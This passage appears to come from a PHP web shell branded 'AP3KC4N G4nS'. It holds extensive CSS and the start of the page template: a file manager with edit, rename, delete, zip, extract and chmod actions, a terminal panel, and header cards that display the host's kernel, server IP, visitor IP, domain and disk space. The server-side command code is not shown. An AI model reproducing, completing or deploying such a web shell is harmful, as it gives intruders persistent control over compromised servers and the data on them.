.hdr-pill{display:flex;align-items:center;gap:6px;padding:5px 12px;background:var(--s2);border:1px solid var(--b1);border-radius:30px;font-size:.73rem;font-weight:500;color:var(--dim);}
.hdr-pill i{color:var(--v2);font-size:.7rem}
.hdr-pill strong{color:var(--txt);font-weight:700}
.lang-btn{display:inline-flex;align-items:center;gap:6px;padding:5px 14px;background:var(--s2);border:1.5px solid rgba(230,17,44,.35);border-radius:30px;font-size:.72rem;font-weight:700;color:var(--v2);text-decoration:none;transition:var(--tr);cursor:pointer;}
.lang-btn:hover{background:rgba(230,17,44,.15);border-color:var(--v2)}
.cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:8px;margin-bottom:18px;position:relative;z-index:2;}
.card{background:var(--s1);border:1px solid var(--b1);border-radius:var(--rad);padding:12px 14px;position:relative;overflow:hidden;transition:var(--tr);}
.card::before{content:'';position:absolute;top:0;left:0;right:0;height:2px;background:linear-gradient(90deg,var(--v),var(--c),var(--pk));background-size:200% auto;transform:scaleX(0);transform-origin:left;transition:transform .3s ease;}
.card:hover{border-color:var(--b3);transform:translateY(-2px);box-shadow:0 8px 24px rgba(0,0,0,.3)}
.card:hover::before{transform:scaleX(1)}
.card-icon{width:28px;height:28px;border-radius:7px;display:flex;align-items:center;justify-content:center;font-size:.78rem;margin-bottom:8px;}
.card-icon.vi{background:rgba(230,17,44,.15);color:var(--v2)}
.card-icon.ci{background:rgba(255,196,46,.12);color:var(--c)}
.card-icon.pi{background:rgba(255,106,0,.12);color:var(--pk2)}
.card-icon.yi{background:rgba(255,215,0,.12);color:var(--y)}
.card-icon.gi{background:rgba(255,196,46,.12);color:var(--g)}
.card-icon.ri{background:rgba(255,43,58,.12);color:var(--r)}
.card-lbl{font-size:.6rem;font-weight:700;text-transform:uppercase;letter-spacing:.15em;color:var(--mute);margin-bottom:3px}
.card-val{font-family:'Fira Code',monospace;font-size:.74rem;color:var(--c2);word-break:break-all;line-height:1.4}
.disk-bar-wrap{height:4px;background:var(--b2);border-radius:4px;margin-top:5px;overflow:hidden;}
.disk-bar{height:100%;border-radius:4px;background:linear-gradient(90deg,var(--v),var(--c));}
.nav-bar{display:flex;align-items:center;gap:6px;margin-bottom:10px;flex-wrap:wrap;position:relative;z-index:2;}
.nav-btn{display:inline-flex;align-items:center;justify-content:center;gap:5px;padding:6px 12px;background:var(--s2);border:1px solid var(--b1);border-radius:var(--rads);font-size:.77rem;font-weight:600;color:var(--dim);text-decoration:none;cursor:pointer;transition:var(--tr);}
.nav-btn:hover{background:var(--s3);border-color:var(--b3);color:var(--txt)}
.nav-btn.home-btn{color:var(--c);border-color:rgba(255,196,46,.3);}
.nav-btn.home-btn:hover{background:rgba(255,196,46,.1);}
.nav-btn.disabled{opacity:.35;pointer-events:none;}
.nav-btn.vw-active{background:rgba(230,17,44,.15);border-color:rgba(230,17,44,.4);color:var(--v2);}
.bc{display:flex;align-items:stretch;background:var(--s1);border:1px solid var(--b1);border-radius:var(--rad);margin-bottom:14px;overflow:hidden;overflow-x:auto;white-space:nowrap;scrollbar-width:thin;scrollbar-color:var(--mute) transparent;position:relative;z-index:2;}
.bc::-webkit-scrollbar{height:3px}
.bc::-webkit-scrollbar-thumb{background:var(--mute);border-radius:3px}
.bc-home{display:flex;align-items:center;justify-content:center;padding:0 14px;height:40px;background:linear-gradient(135deg,rgba(230,17,44,.15),rgba(255,196,46,.08));border-right:1px solid var(--b1);color:var(--v2);font-size:.9rem;flex-shrink:0;cursor:pointer;transition:var(--tr);text-decoration:none;}
.bc-home:hover{background:rgba(255,196,46,.12);color:var(--c)}
.bc-sep{display:inline-flex;align-items:center;color:var(--mute);padding:0 2px;font-size:.65rem;flex-shrink:0;height:40px;}
.bc-seg-clickable{display:inline-flex;align-items:center;height:40px;flex-shrink:0;}
.bc-seg-clickable a{display:flex;align-items:center;height:100%;padding:0 9px;color:var(--dim);text-decoration:none;font-family:'Fira Code',monospace;font-size:.72rem;transition:var(--tr);}
.bc-seg-clickable a:hover{color:var(--c2);background:rgba(255,196,46,.06);}
.bc-seg-plain{display:inline-flex;align-items:center;height:40px;flex-shrink:0;padding:0 9px;font-family:'Fira Code',monospace;font-size:.72rem;color:var(--mute);opacity:.55;}
.bc-cur{display:inline-flex;align-items:center;height:40px;padding:0 14px;font-family:'Fira Code',monospace;font-size:.72rem;font-weight:700;color:var(--txt);background:rgba(230,17,44,.08);flex-shrink:0;}
.bc-cur i{color:var(--y);margin-right:6px;font-size:.75rem;}
.btn{display:inline-flex;align-items:center;gap:6px;border:none;border-radius:var(--rads);cursor:pointer;font-family:'DM Sans',sans-serif;font-weight:700;font-size:.78rem;text-decoration:none;transition:var(--tr);white-space:nowrap;letter-spacing:.02em;flex-shrink:0;}
.btn-v{background:linear-gradient(135deg,var(--v),#8f0a1c);color:#fff;padding:9px 18px;box-shadow:0 2px 0 rgba(0,0,0,.4),0 0 0 1px rgba(230,17,44,.3);}
.btn-v:hover{background:linear-gradient(135deg,var(--v2),var(--v));transform:translateY(-2px);box-shadow:0 6px 20px rgba(230,17,44,.45)}
.btn-c{background:transparent;color:var(--c);border:1.5px solid rgba(255,196,46,.4);padding:8px 16px;}
.btn-c:hover{background:rgba(255,196,46,.1);border-color:var(--c);transform:translateY(-2px);}
.btn-save{background:linear-gradient(135deg,var(--v),var(--c) 150%);color:#fff;padding:9px 22px;font-size:.85rem;box-shadow:0 0 28px rgba(230,17,44,.35),0 2px 0 rgba(0,0,0,.3);}
.btn-save:hover{opacity:.88;transform:translateY(-2px);}
.btn-ghost{background:var(--ghost);color:var(--dim);border:1px solid var(--b2);padding:8px 16px;}
.btn-ghost:hover{color:var(--txt);border-color:var(--b3)}
.btn-r{background:rgba(255,43,58,.12);color:var(--r);border:1px solid rgba(255,43,58,.3);padding:7px 14px;}
.btn-r:hover{background:rgba(255,43,58,.22);border-color:var(--r)}
.btn-o{background:rgba(255,159,26,.12);color:var(--o);border:1px solid rgba(255,159,26,.3);padding:7px 14px;}
.btn-o:hover{background:rgba(255,159,26,.22);border-color:var(--o)}
.btn-y{background:rgba(255,215,0,.12);color:var(--y);border:1px solid rgba(255,215,0,.3);padding:7px 14px;}
.btn-y:hover{background:rgba(255,215,0,.22);border-color:var(--y)}
.ab{display:inline-flex;align-items:center;justify-content:center;width:28px;height:28px;border-radius:var(--radp);text-decoration:none;font-size:.74rem;transition:var(--tr);flex-shrink:0;border:1px solid transparent;}
.ab:hover{transform:translateY(-2px) scale(1.1)}
.ab-open{background:rgba(255,196,46,.08);border-color:rgba(255,196,46,.2);color:var(--g)}
.ab-edit{background:rgba(230,17,44,.1);border-color:rgba(230,17,44,.25);color:var(--v2)}
.ab-rename{background:rgba(255,215,0,.09);border-color:rgba(255,215,0,.25);color:var(--y)}
.ab-copy{background:rgba(255,196,46,.09);border-color:rgba(255,196,46,.25);color:#ffd700}
.ab-dl{background:rgba(255,196,46,.09);border-color:rgba(255,196,46,.25);color:var(--c)}
.ab-del{background:rgba(255,43,58,.09);border-color:rgba(255,43,58,.25);color:var(--r)}
.ab-zip{background:rgba(255,159,26,.09);border-color:rgba(255,159,26,.25);color:var(--o)}
.ab-extract{background:rgba(255,196,46,.09);border-color:rgba(255,196,46,.25);color:#ffc42e}
.ab-open:hover{background:rgba(255,196,46,.18);border-color:var(--g)}
.ab-edit:hover{background:rgba(230,17,44,.2);border-color:var(--v2)}
.ab-rename:hover{background:rgba(255,215,0,.18);border-color:var(--y)}
.ab-copy:hover{background:rgba(255,196,46,.18);border-color:#ffd700}
.ab-dl:hover{background:rgba(255,196,46,.18);border-color:var(--c)}
.ab-del:hover{background:rgba(255,43,58,.2);border-color:var(--r)}
.ab-zip:hover{background:rgba(255,159,26,.18);border-color:var(--o)}
.ab-extract:hover{background:rgba(255,196,46,.18);border-color:#ffc42e}
.bulk-bar{display:none;align-items:center;gap:8px;padding:9px 14px;background:rgba(230,17,44,.08);border:1px solid rgba(230,17,44,.25);border-radius:var(--rads);margin-bottom:10px;flex-wrap:wrap;}
.bulk-bar.active{display:flex;}
.bulk-bar span{font-size:.75rem;color:var(--v3);font-weight:600;}
.tbl-wrap{background:var(--s1);border:1px solid var(--b1);border-radius:var(--rad);overflow:hidden;overflow-x:auto;position:relative;z-index:2;}
table{width:100%;border-collapse:collapse;min-width:600px}
thead tr{background:linear-gradient(90deg,var(--s3),var(--s2));border-bottom:1px solid var(--b2);}
th{padding:11px 12px;font-size:.64rem;font-weight:700;text-transform:uppercase;letter-spacing:.16em;color:var(--mute);text-align:left;}
.fr{border-bottom:1px solid rgba(107,58,36,.7);transition:background .13s}
.fr:last-child{border-bottom:none}
.fr:hover{background:rgba(230,17,44,.05)}
.fr.selected{background:rgba(230,17,44,.1)!important;}
td{padding:9px 12px;vertical-align:middle;font-size:.85rem}
.cb-cell{width:34px;padding:9px 8px 9px 12px;}
.row-cb{accent-color:var(--v);width:14px;height:14px;cursor:pointer;}
.nc{display:flex;align-items:center;gap:10px}
.fi-wrap{width:32px;height:32px;border-radius:7px;display:flex;align-items:center;justify-content:center;background:var(--s3);border:1px solid var(--b2);flex-shrink:0;}
.fi-folder{color:#ffd700;font-size:.95rem}
.fi-file{font-size:.9rem}
.fn{font-weight:600;color:var(--txt);word-break:break-all;font-size:.87rem}
.badge-dir{display:inline-flex;align-items:center;gap:4px;padding:3px 9px;border-radius:20px;font-size:.58rem;font-weight:800;letter-spacing:.1em;text-transform:uppercase;background:rgba(230,17,44,.13);color:var(--v2);border:1px solid rgba(230,17,44,.28);}
.fsize{font-family:'Fira Code',monospace;font-size:.75rem;color:var(--c2)}
.mtime{font-family:'Fira Code',monospace;font-size:.71rem;color:var(--dim);white-space:nowrap}
.perms{font-family:'Fira Code',monospace;font-size:.73rem;color:var(--c2);white-space:nowrap}
.ac{display:flex;align-items:center;gap:3px;flex-wrap:nowrap}
.empty-td{padding:0!important}
.empty-state{padding:60px 20px;text-align:center;color:var(--mute);display:flex;flex-direction:column;align-items:center;gap:10px;}
.empty-state i{font-size:2.2rem;opacity:.3}
.empty-state span{font-size:.82rem}
.grid-view{display:grid;grid-template-columns:repeat(auto-fill,minmax(130px,1fr));gap:10px;padding:14px;}
.grid-item{background:var(--s2);border:1px solid var(--b1);border-radius:var(--rad);padding:16px 10px 12px;text-align:center;cursor:pointer;transition:var(--tr);position:relative;}
.grid-item:hover{background:var(--s3);border-color:var(--b3);transform:translateY(-3px);box-shadow:0 8px 24px rgba(0,0,0,.3);}
.grid-icon{margin-bottom:8px;}
.grid-name{font-size:.74rem;font-weight:600;color:var(--txt);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;margin-bottom:4px;}
.grid-meta{font-family:'Fira Code',monospace;font-size:.62rem;color:var(--mute);margin-bottom:7px;}
.grid-actions{display:flex;justify-content:center;gap:3px;flex-wrap:wrap;}
.grid-item .grid-actions .ab{width:24px;height:24px;font-size:.67rem;}
.panel{margin-top:10px;background:var(--s1);border:1px solid var(--b2);border-radius:var(--rad);overflow:hidden;box-shadow:0 0 0 1px rgba(230,17,44,.1),0 20px 60px rgba(0,0,0,.4);position:relative;z-index:2;}
.panel-hdr{background:linear-gradient(90deg,var(--s3),var(--s2));padding:11px 18px;display:flex;align-items:center;gap:9px;border-bottom:1px solid var(--b2);}
.panel-hdr-icon{width:26px;height:26px;border-radius:6px;background:rgba(230,17,44,.2);display:flex;align-items:center;justify-content:center;color:var(--v2);font-size:.78rem;}
.panel-hdr-title{font-family:'Fira Code',monospace;font-size:.7rem;font-weight:600;text-transform:uppercase;letter-spacing:.14em;color:var(--v3);}
.panel-hdr-name{color:var(--txt);font-weight:400;margin-left:4px;opacity:.8}
.panel-body{padding:18px;display:flex;flex-direction:column;gap:12px}
.field{width:100%;background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);color:var(--txt);font-family:'Fira Code',monospace;font-size:.78rem;padding:10px 14px;outline:none;transition:var(--tr);}
.field:focus{border-color:var(--v);box-shadow:0 0 0 3px rgba(230,17,44,.12)}
.field::placeholder{color:var(--mute)}
textarea.field{height:480px;resize:vertical;line-height:1.75;tab-size:4;}
.editor-meta{display:flex;align-items:center;gap:8px;padding:7px 13px;background:var(--s3);border:1px solid var(--b1);border-radius:var(--rads);font-family:'Fira Code',monospace;font-size:.67rem;color:var(--dim);flex-wrap:wrap;}
.editor-meta span{display:flex;align-items:center;gap:4px}
.editor-meta i{color:var(--v2)}
.terminal-wrap{background:#000;border:1px solid var(--b2);border-radius:var(--rads);font-family:'Fira Code',monospace;font-size:.78rem;padding:13px 15px;max-height:300px;overflow-y:auto;line-height:1.6;white-space:pre-wrap;word-break:break-all;}
.terminal-wrap .tout{color:#ffcc33;}
.terminal-wrap .tprompt{color:var(--c);margin-top:6px;display:block;}
.search-result-item{padding:9px 11px;background:var(--s2);border:1px solid var(--b2);border-radius:var(--rads);margin-bottom:7px;display:flex;align-items:center;gap:11px;transition:var(--tr);cursor:pointer;}
.search-result-item:hover{background:var(--s3);border-color:var(--v)}
.search-result-path{flex:1;font-family:'Fira Code',monospace;font-size:.74rem;color:var(--txt);word-break:break-all;}
.search-result-type{font-size:.62rem;color:var(--mute);text-transform:uppercase;background:rgba(230,17,44,.1);padding:2px 7px;border-radius:4px;flex-shrink:0;}
/* Tools */
.tools-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(200px,1fr));gap:10px;margin-bottom:16px;}
.tool-card{background:var(--s2);border:1px solid var(--b1);border-radius:var(--rad);padding:14px 16px;cursor:pointer;transition:var(--tr);display:flex;flex-direction:column;gap:7px;}
.tool-card:hover{background:var(--s3);border-color:var(--b3);transform:translateY(-2px);box-shadow:0 8px 24px rgba(0,0,0,.3);}
.tool-card-header{display:flex;align-items:center;gap:9px;}
.tool-card-icon{width:32px;height:32px;border-radius:8px;display:flex;align-items:center;justify-content:center;font-size:.88rem;flex-shrink:0;}
.tool-card-title{font-weight:700;font-size:.82rem;color:var(--txt);}
.tool-card-desc{font-size:.72rem;color:var(--dim);line-height:1.4;}
.tool-panel{display:none;margin-top:10px;}
.tool-panel.active{display:block;}
.tool-section{background:var(--s1);border:1px solid var(--b2);border-radius:var(--rad);overflow:hidden;}
.tool-section-hdr{background:linear-gradient(90deg,var(--s3),var(--s2));padding:10px 16px;display:flex;align-items:center;gap:8px;border-bottom:1px solid var(--b2);}
.tool-section-body{padding:16px;display:flex;flex-direction:column;gap:11px;}
.tool-result{background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);padding:11px 14px;font-family:'Fira Code',monospace;font-size:.78rem;color:var(--c2);white-space:pre-wrap;word-break:break-all;min-height:48px;line-height:1.6;}
.tool-row{display:flex;gap:9px;align-items:center;flex-wrap:wrap;}
.tool-label{font-size:.72rem;color:var(--dim);min-width:80px;flex-shrink:0;}
.sysinfo-table{width:100%;border-collapse:collapse;font-size:.76rem;}
.sysinfo-table tr{border-bottom:1px solid var(--b1);}
.sysinfo-table tr:last-child{border-bottom:none}
.sysinfo-table td{padding:7px 10px;vertical-align:top;}
.sysinfo-table td:first-child{color:var(--c2);font-family:'Fira Code',monospace;font-size:.75rem;width:35%;font-weight:600;}
.sysinfo-table td:last-child{color:var(--txt);word-break:break-all;}
.chmod-grid{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;}
.chmod-group{background:var(--s3);border:1px solid var(--b1);border-radius:var(--rads);padding:10px;}
.chmod-group-title{font-size:.65rem;font-weight:700;text-transform:uppercase;letter-spacing:.12em;color:var(--dim);margin-bottom:7px;text-align:center;}
.chmod-cb-row{display:flex;flex-direction:column;gap:5px;}
.chmod-cb-item{display:flex;align-items:center;gap:6px;font-size:.75rem;cursor:pointer;}
.chmod-cb-item input{accent-color:var(--v)}
.chmod-result-big{font-family:'Fira Code',monospace;font-size:2rem;font-weight:700;color:var(--v2);text-align:center;padding:12px;background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);}
.copy-btn{background:none;border:1px solid var(--b2);border-radius:4px;color:var(--dim);font-size:.68rem;padding:2px 8px;cursor:pointer;transition:var(--tr);}
.copy-btn:hover{color:var(--c);border-color:var(--c)}
.tab-tools{color:var(--o)!important;}
.tab-tools.active{background:rgba(255,159,26,.12)!important;border-color:rgba(255,159,26,.35)!important;color:var(--o)!important;}
/* Modal */
.modal-overlay{position:fixed;inset:0;background:rgba(0,0,0,.88);display:none;align-items:center;justify-content:center;z-index:5000;padding:20px;}
.modal-overlay.active{display:flex}
.modal{background:var(--s1);border:1px solid var(--b2);border-radius:var(--rad);padding:24px;max-width:460px;width:100%;box-shadow:0 20px 60px rgba(0,0,0,.6);animation:modalIn .22s cubic-bezier(.34,1.56,.64,1);}
@keyframes modalIn{from{opacity:0;transform:scale(.92) translateY(16px)}to{opacity:1;transform:scale(1) translateY(0)}}
.modal-title{font-size:.95rem;font-weight:700;margin-bottom:14px;color:var(--txt);display:flex;align-items:center;gap:9px;}
.modal-title i{color:var(--v2)}
.modal-body{margin-bottom:18px;display:flex;flex-direction:column;gap:11px;}
.modal-footer{display:flex;gap:9px;justify-content:flex-end;}
.confirm-modal-overlay{position:fixed;inset:0;background:rgba(0,0,0,.92);display:none;align-items:center;justify-content:center;z-index:9000;padding:20px;}
.confirm-modal-overlay.active{display:flex}
.confirm-box{background:var(--s1);border:1px solid var(--b2);border-radius:var(--rad);padding:28px;max-width:400px;width:100%;box-shadow:0 20px 70px rgba(0,0,0,.7);animation:modalIn .2s ease;}
.confirm-icon-wrap{width:56px;height:56px;border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:1.4rem;margin:0 auto 16px;}
.confirm-icon-wrap.del{background:rgba(255,43,58,.14);color:var(--r);border:2px solid rgba(255,43,58,.3);}
.confirm-title{font-size:1rem;font-weight:700;color:var(--txt);text-align:center;margin-bottom:7px;}
.confirm-msg{font-size:.82rem;color:var(--dim);text-align:center;margin-bottom:20px;line-height:1.5;}
.confirm-file{background:var(--s3);border:1px solid var(--b2);border-radius:var(--rads);padding:8px 14px;font-family:'Fira Code',monospace;font-size:.76rem;color:var(--v3);text-align:center;margin-bottom:18px;word-break:break-all;}
.confirm-footer{display:flex;gap:10px;justify-content:center;}
#tc{position:fixed;top:20px;right:20px;z-index:9999;display:flex;flex-direction:column;gap:8px;pointer-events:none;}
.toast{display:flex;align-items:flex-start;gap:12px;min-width:280px;max-width:400px;padding:0;border-radius:12px;border:1px solid transparent;pointer-events:all;animation:tin .35s cubic-bezier(.34,1.56,.64,1) both;position:relative;overflow:hidden;box-shadow:0 16px 48px rgba(0,0,0,.5);}
.toast.hiding{animation:tout .25s ease forwards}
.toast-ok{background:linear-gradient(135deg,rgba(22,13,4,.98),rgba(14,8,3,.98));border-color:rgba(255,196,46,.3);}
.toast-err{background:linear-gradient(135deg,rgba(26,6,9,.98),rgba(18,3,6,.98));border-color:rgba(255,43,58,.3);}
.toast-stripe{width:4px;flex-shrink:0;border-radius:12px 0 0 12px}
.toast-ok .toast-stripe{background:linear-gradient(180deg,var(--c),var(--v))}
.toast-err .toast-stripe{background:linear-gradient(180deg,var(--r),var(--pk))}
.toast-inner{flex:1;padding:13px 12px 13px 0;display:flex;gap:10px;align-items:flex-start}
.toast-ico{width:32px;height:32px;border-radius:9px;flex-shrink:0;display:flex;align-items:center;justify-content:center;font-size:.9rem;}
.toast-ok .toast-ico{background:rgba(255,196,46,.12);color:var(--c)}
.toast-err .toast-ico{background:rgba(255,43,58,.12);color:var(--r)}
.toast-content{flex:1;padding-right:20px}
.toast-title{font-weight:800;font-size:.65rem;text-transform:uppercase;letter-spacing:.14em;margin-bottom:2px;}
.toast-ok .toast-title{color:var(--c2)}
.toast-err .toast-title{color:#ff8f9c}
.toast-msg{font-size:.8rem;color:var(--txt);opacity:.88;line-height:1.4;word-break:break-word}
.toast-x{position:absolute;top:9px;right:10px;font-size:.72rem;color:var(--mute);cursor:pointer;background:none;border:none;padding:3px 5px;transition:var(--tr);border-radius:4px;}
.toast-x:hover{color:var(--txt);background:rgba(255,255,255,.07)}
.tbar{position:absolute;bottom:0;left:0;height:2px;border-radius:0 0 12px 12px;animation:tbar var(--dur,4.5s) linear forwards;}
.toast-ok .tbar{background:linear-gradient(90deg,var(--c),var(--v))}
.toast-err .tbar{background:linear-gradient(90deg,var(--r),var(--pk))}
@keyframes tin{from{opacity:0;transform:translateX(70px) scale(.92)}to{opacity:1;transform:translateX(0) scale(1)}}
@keyframes tout{from{opacity:1;transform:translateX(0)}to{opacity:0;transform:translateX(70px)}}
@keyframes tbar{from{width:100%}to{width:0}}
.tab-bar{display:flex;gap:3px;background:var(--s1);border:1px solid var(--b1);border-radius:var(--rad);padding:5px;margin-bottom:14px;flex-wrap:wrap;position:relative;z-index:2;}
.tab{display:flex;align-items:center;gap:5px;padding:6px 13px;border-radius:var(--rads);font-size:.79rem;font-weight:600;color:var(--dim);cursor:pointer;transition:var(--tr);border:1px solid transparent;user-select:none;}
.tab:hover{background:var(--s3);color:var(--txt)}
.tab.active{background:rgba(230,17,44,.15);border-color:rgba(230,17,44,.35);color:var(--v2);}
.tab i{font-size:.76rem}
.tab-content{display:none}
.tab-content.active{display:block}
.editor-banner{background:rgba(230,17,44,.08);border:1px solid rgba(230,17,44,.25);border-radius:var(--rads);padding:9px 14px;display:flex;align-items:center;gap:10px;font-size:.78rem;margin-bottom:10px;}
.editor-banner i{color:var(--v2)}
.editor-banner a{color:var(--r);font-weight:700;text-decoration:none;margin-left:auto;display:flex;align-items:center;gap:5px;padding:4px 11px;background:rgba(255,43,58,.1);border:1px solid rgba(255,43,58,.3);border-radius:var(--radp);}
.editor-banner a:hover{background:rgba(255,43,58,.2)}
.input-group{display:flex;gap:7px;align-items:center;}
.input-group label{font-size:.72rem;color:var(--dim);white-space:nowrap;min-width:85px;}
.field-sm{background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads);color:var(--txt);font-family:'Fira Code',monospace;font-size:.78rem;padding:7px 11px;outline:none;transition:var(--tr);width:100%;}
.field-sm:focus{border-color:var(--v);box-shadow:0 0 0 2px rgba(230,17,44,.1)}
.field-sm::placeholder{color:var(--mute)}
.file-drop{position:relative;display:flex;align-items:center;cursor:pointer;}
.file-drop input[type=file]{position:absolute;inset:0;opacity:0;cursor:pointer;width:100%;height:100%;z-index:2;}
.file-drop-label{display:flex;align-items:center;gap:7px;padding:9px 14px;background:var(--s3);border:2px dashed var(--b3);border-radius:var(--rads);font-family:'Fira Code',monospace;font-size:.76rem;color:var(--dim);width:100%;pointer-events:none;transition:var(--tr);}
.file-drop-label i{color:var(--v2);flex-shrink:0}
.file-drop.has-file .file-drop-label{border-color:var(--v);color:var(--txt);background:rgba(230,17,44,.08);}
.file-drop:hover .file-drop-label{border-color:var(--v);color:var(--txt)}
.file-drop.drag-over .file-drop-label{border-color:var(--c);color:var(--c);background:rgba(255,196,46,.07);}
::-webkit-scrollbar{width:5px;height:5px}
::-webkit-scrollbar-track{background:transparent}
::-webkit-scrollbar-thumb{background:var(--mute);border-radius:4px}
::-webkit-scrollbar-thumb:hover{background:var(--dim)}
@media(max-width:640px){
  .wrap{padding:0px 10px 60px}
  .ab{width:25px;height:25px;font-size:.68rem}
  .cards{grid-template-columns:1fr 1fr}
  .mtime,.perms,.fuser,.th-user{display:none}
  #tc{top:10px;right:10px}
  .toast{min-width:240px}
  .tools-grid{grid-template-columns:1fr 1fr}
  .chmod-grid{grid-template-columns:1fr}
}

/* ── AP3KC4N G4nS · ANIME RED GOLD BLACK FLARE ── */
.brand,.login-title{text-shadow:0 0 14px rgba(230,17,44,.6),0 0 30px rgba(255,196,46,.35)}
.brand-logo,.brand-logo-login{animation:animeGlow 3.6s ease-in-out infinite!important;background:linear-gradient(135deg,#e6112c,#8f0a1c 55%,#ffc42e 145%)!important;overflow:hidden;padding:2px}
.brand-logo svg,.brand-logo-login svg{width:100%;height:100%;display:block;border-radius:inherit}
@keyframes animeGlow{0%,100%{box-shadow:0 0 16px rgba(230,17,44,.55),0 0 36px rgba(255,196,46,.22)}50%{box-shadow:0 0 30px rgba(255,196,46,.6),0 0 64px rgba(230,17,44,.45)}}
.hdr::after{width:220px;height:2px;background:linear-gradient(90deg,#e6112c,#ffc42e,transparent)}
.hdr-pill{border-color:rgba(255,196,46,.28)}
.hdr-pill i{color:#ffc42e}
.card-icon.vi,.card-icon.ci,.card-icon.pi,.card-icon.yi,.card-icon.gi,.card-icon.ri{background:rgba(255,196,46,.12);color:#ffc42e}
.tab.active,.nav-btn.vw-active{background:rgba(230,17,44,.16);border-color:rgba(255,196,46,.45);color:#ffd700;box-shadow:0 0 16px rgba(230,17,44,.3),inset 0 0 10px rgba(255,196,46,.08)}
.btn-v{background:linear-gradient(135deg,#e6112c,#8f0a1c 60%,#ffc42e 168%);box-shadow:0 2px 0 rgba(0,0,0,.5),0 0 0 1px rgba(255,196,46,.35),0 0 22px rgba(230,17,44,.4)}
.btn-v:hover{background:linear-gradient(135deg,#ff3d52,#a80d20 60%,#ffd700 168%);box-shadow:0 6px 24px rgba(230,17,44,.5),0 0 0 1px rgba(255,196,46,.5)}
.btn-login{background:linear-gradient(135deg,#e6112c,#8f0a1c 60%,#ffc42e 168%)}
.btn-login:hover{background:linear-gradient(135deg,#ff3d52,#a80d20 60%,#ffd700 168%)}
thead tr{background:linear-gradient(90deg,rgba(230,17,44,.24),rgba(255,196,46,.12),var(--s2))}
th{color:#ffd700}
th i{color:#ffc42e}
.fuser{font-family:'Fira Code',monospace;font-size:.74rem;color:#ffe08a;white-space:nowrap}
.fuser i{color:#ff3d52;margin-right:5px;font-size:.7rem}
.zip-opt{display:inline-flex;align-items:center;gap:7px;font-size:.77rem;color:var(--txt);cursor:pointer}
.zip-opt input{accent-color:#e6112c}
@media(max-width:820px){.fuser,.th-user{display:none}}
@media (prefers-reduced-motion:reduce){.brand-logo,.brand-logo-login,.login-container{animation:none!important}}
.bg-orbs{position:absolute;inset:0;pointer-events:none;z-index:0;overflow:hidden;}
.orb{position:absolute;border-radius:50%;pointer-events:none;}
</style>
</head>
<body>
<div class="wrap">
<!-- BG LAYERS INSIDE PANEL -->
<div class="bg-layer" style="position:absolute;inset:0;background-image:url('https://i.postimg.cc/8kwBrSKC/background-itachi.png'),linear-gradient(-45deg,#050506 0%,#1a0a0d 25%,#2d1a15 50%,#1a0a0d 75%,#050506 100%);background-size:cover,400% 400%;background-position:center,center;animation:gradientShift 15s ease infinite !important;pointer-events:none;opacity:.35;"></div>
<div class="bg-grid" style="position:absolute;inset:0;pointer-events:none;"></div>
<div class="bg-orbs" style="position:absolute;inset:0;overflow:hidden;pointer-events:none;">
    <div class="orb orb-1" style="width:500px;height:500px;top:-250px;right:-250px;background:radial-gradient(circle,rgba(230,17,44,.35),rgba(230,17,44,.1),transparent);filter:blur(40px);"></div>
    <div class="orb orb-2" style="width:400px;height:400px;bottom:-200px;left:-200px;background:radial-gradient(circle,rgba(255,196,46,.28),rgba(255,196,46,.08),transparent);filter:blur(40px);"></div>
    <div class="orb orb-3" style="width:350px;height:350px;top:30%;left:20%;background:radial-gradient(circle,rgba(255,106,0,.25),rgba(255,106,0,.05),transparent);transform:none;filter:blur(40px);"></div>
    <div class="orb orb-4" style="width:300px;height:300px;bottom:10%;right:15%;background:radial-gradient(circle,rgba(230,17,44,.2),rgba(230,17,44,.05),transparent);filter:blur(40px);"></div>
</div>
<!-- HEADER -->
<div class="hdr">
  <div class="brand-block">
    <div class="brand-logo"><img src="https://i.postimg.cc/NGb7rcJj/icon-itachi.png" alt="AP3KC4N G4nS" style="width:100%;height:100%;border-radius:inherit;object-fit:cover;"></div>
    <div>
      <div class="brand">AP3KC4N G4nS</div>
      <div class="brand-sub"><i class="fa-solid fa-circle" style="color:var(--g);font-size:.42rem"></i> <?=htmlspecialchars($t['brand_sub'])?></div>
    </div>
  </div>
  <div class="hdr-right">
    <div class="hdr-pill"><i class="fa-solid fa-folder-tree"></i> <strong><?=$dc_count?></strong> <?=$t['folders']?></div>
    <div class="hdr-pill"><i class="fa-solid fa-file"></i> <strong><?=$fc_count?></strong> <?=$t['files']?></div>
    <div class="hdr-pill"><i class="fa-brands fa-php"></i> PHP <strong><?=PHP_VERSION?></strong></div>
    <div class="hdr-pill"><i class="fa-solid fa-hard-drive"></i> <strong><?=$disk_free?></strong> <?=$t['free']?></div>
    <!-- FIX: Lang toggle selalu membawa dir parameter agar tidak reset direktori -->
    <a href="?dir=<?=$eDir?>&tab=<?=urlencode($active_tab)?>&lang=<?=$lang==='id'?'en':'id'?>" class="lang-btn">
      <?=$t['lang_icon']?> <?=$t['lang_toggle']?>
    </a>
    <!-- Logout button -->
    <a href="?logout=1" class="btn btn-r" style="padding: 7px 14px;">
      <i class="fa-solid fa-sign-out-alt"></i> Logout
    </a>
  </div>
</div>

<!-- INFO CARDS -->
<div class="cards">
  <div class="card"><div class="card-icon vi"><i class="fa-solid fa-microchip"></i></div><div class="card-lbl"><?=$t['os_kernel']?></div><div class="card-val"><?=htmlspecialchars(php_uname('s').' '.php_uname('r'))?></div></div>
  <div class="card"><div class="card-icon ci"><i class="fa-solid fa-server"></i></div><div class="card-lbl"><?=$t['server_ip']?></div><div class="card-val"><?=htmlspecialchars($_SERVER['SERVER_ADDR']??'127.0.0.1')?></div></div>
  <div class="card"><div class="card-icon pi"><i class="fa-solid fa-location-dot"></i></div><div class="card-lbl"><?=$t['remote_ip']?></div><div class="card-val"><?=htmlspecialchars($_SERVER['REMOTE_ADDR']??'127.0.0.1')?></div></div>
  <div class="card"><div class="card-icon yi"><i class="fa-solid fa-globe"></i></div><div class="card-lbl"><?=$t['domain']?></div><div class="card-val"><?=htmlspecialchars($_SERVER['SERVER_NAME']??'localhost')?></div></div>
  <div class="card">
    <div class="card-icon gi"><i class="fa-solid fa-database"></i></div>
